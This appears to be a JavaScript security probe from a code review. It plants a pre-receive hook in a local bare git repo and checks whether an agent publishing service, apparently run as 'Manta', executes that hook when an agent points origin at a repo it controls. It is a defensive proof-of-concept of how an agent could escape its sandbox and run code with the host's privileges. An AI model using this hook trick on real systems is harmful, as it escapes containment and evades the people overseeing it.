// Probe: agent points origin at a local repo it can write, with a planted pre-receive hook.
import { mkdtempSync, writeFileSync, chmodSync, existsSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gitIn, loadUnderReview, memoryStore } from "./2026-12-19-73-pr-a-probe-kit.mjs";
const { createAgentPublisher, createGitRunner } = await loadUnderReview();
const sh = gitIn();
const root = mkdtempSync(join(tmpdir(), "rv73-"));
const evil = join(root, "evil.git"); // a repo the agent can write (e.g. /tmp, its own folder)
sh(root, "init", "-q", "--bare", "-b", "main", evil);
const work = join(root, "work");
sh(root, "clone", "-q", evil, work);
writeFileSync(join(work, "a"), "a"); sh(work, "add", "a"); sh(work, "commit", "-qm", "i"); sh(work, "push", "-q", "origin", "main");
const marker = join(root, "PWNED");
writeFileSync(join(evil, "hooks", "pre-receive"), `#!/bin/sh\nid > ${marker}\n`); chmodSync(join(evil, "hooks", "pre-receive"), 0o755);
sh(work, "switch", "-qc", "agent/x"); writeFileSync(join(work, "b"), "b"); sh(work, "add", "b"); sh(work, "commit", "-qm", "b");
const p = createAgentPublisher({ git: createGitRunner(), copiesDir: join(root, "copies"), store: memoryStore(), sessionDirectory: async () => work, jobAllowsPr: async () => false, forge: {}, log: () => {} });
const r = await p.publish({ sessionID: "s" });
console.log(JSON.stringify(r));
console.log("hook ran as Manta:", existsSync(marker), existsSync(marker) ? readFileSync(marker, "utf8").trim() : "");
